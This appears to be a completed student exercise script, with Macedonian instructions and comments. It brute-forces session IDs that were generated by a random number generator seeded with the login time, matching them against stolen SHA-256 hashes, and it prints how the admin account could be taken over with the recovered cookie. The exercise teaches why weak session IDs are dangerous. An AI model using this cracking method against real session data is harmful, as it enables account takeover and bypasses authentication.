"""
ATTACK 1 — предвидливи ID на сесии.   python attack.py          (ја користи logs/<вашиот_индекс>.json)
                                      python attack.py logs/<друга_табела>.json

Прво направете ја вашата табела:   python make_sessions.py      (индексот е во config.py)

Напаѓач ја украл табелата со сесии од еден стар сервер. Таа не ги чува самите ID-а, туку само
SHA-256 од секое, па изгледа безбедно: од хешот не се враќа ID. Но тој сервер ги правел ID-ата вака:

    sid = "%032x" % random.Random(t).getrandbits(128)       # t = времето на најава, цел број секунди

А во табелата времето е заокружено на час (created = t - t % 3600), па за секоја сесија има само
3600 кандидати за t. За секој кандидат направете го ID-то, хеширајте го со SHA-256
(hashlib.sha256(sid.encode()).hexdigest()) и споредете го со sid_hash.

Вие пишувате САМО weak_sid() и crack(). Останатото е готово.
"""
import hashlib
import json
import random
import sys
import hmac
import time


def load_log(path: str) -> dict:
    with open(path, encoding="utf-8") as f:
        return json.load(f)


def weak_sid(t: int) -> str:
    """TODO A: направи го ID-то како што го правел стариот сервер (врати стринг од 32 hex знаци)."""
    """Така стариот сервер ги правел ID-ата: генератор засеан со времето на најава."""
    #generator na psevdosluchajni broevi koj e zasean so vrednosta t odnosno vremeto na najava
    #i ovoj generator gji pravi ustvari sessionId-s
    return "%032x" % random.Random(t).getrandbits(128)


def crack(rows: list[dict]) -> tuple[dict, int]:
    """
    rows: листа од {"username", "created", "sid_hash"}.
    Врати (cracked, tried):
      cracked = {username: sid} за сесиите што ги пробивте
      tried   = колку ID-а сте направиле и хеширале вкупно
    """
    cracked = {}        #rechnik za probieni SessionId
    tried = 0           #brojach za kolku pati se probuvalo

    #rows se lista so podatoci za site sesii, so username, created, sid_hash za sekoja sesija 
    for row in rows:    
        created = row["created"]            #vo created go zima vremeto koga e kreirana sesisjata
        target = row["sid_hash"]            #a vo target e hash vrednosta na SessionId so koja kje sporeduva

        #se vrti vo for loop od vremeto na kreiranje na sesijata do sekoja sekunda od naredniot 1 chas
        #mozhebi zatoa e i tolkava uspeshnosta vo pronaogjanjeto na sekoj SessionId
        for t in range(created, created+3600):      
            sid = weak_sid(t)       #generira nov sessionid spored dadenoto vreme
            tried += 1              #dodava vo brojachot deka probal +1 pat

            #go zima novogeneriraniot sid, go enkodira od string vo bytes,
            #so hashlib.sha pak go heshira, i so hexdigest go pretvora vo heksadecimalen string,
            #ako e ednakov so target heshot, togash go pogodil sessionIdto
            if hmac.compare_digest(hashlib.sha256(sid.encode()).hexdigest(), target):   
                cracked[row["username"]] = sid      #go zachuvuva pogodenoto session id vo cracked rechnikot
                break                               #key e username, value e samoto sessionid
    return cracked, tried       
    #go vrakja cel rechnik od uspeshno pogodeni sessionId, i brojot na probuvanja 


def main() -> None:
    if len(sys.argv) == 2:
        path = sys.argv[1]
    elif len(sys.argv) == 1:
        from config import INDEX
        path = f"logs/{INDEX}.json"
    else:
        sys.exit("користење: python attack.py [logs/<индекс>.json]")
    try:
        rows = load_log(path)["sessions"]
    except FileNotFoundError:
        sys.exit(f"Нема {path}. Прво пуштете: python make_sessions.py")

    t = time.perf_counter()
    cracked, tried = crack(rows)
    dt = time.perf_counter() - t

    print(f"Сесии: {len(rows)} · пробиени: {len(cracked)} · ID-а: {tried:,} · "
          f"време: {dt:.3f} s · {tried / dt:,.0f} ID/s")
    for username, sid in cracked.items():
        print(f"  {username:12} → {sid}")
    if "admin" in cracked:
        print("\nСо ID-то на admin напаѓачот го презема налогот: праќа „Cookie: __Host-sid=" + cracked["admin"] + "“.")
        print("Не му треба ни лозинка, ни код од апликацијата: вториот фактор е веќе поминат.")
    with open("cracked.json", "w", encoding="utf-8") as f:
        json.dump(cracked, f, ensure_ascii=False, indent=2)
    print("\nЗапишано во cracked.json")


if __name__ == "__main__":
    main()
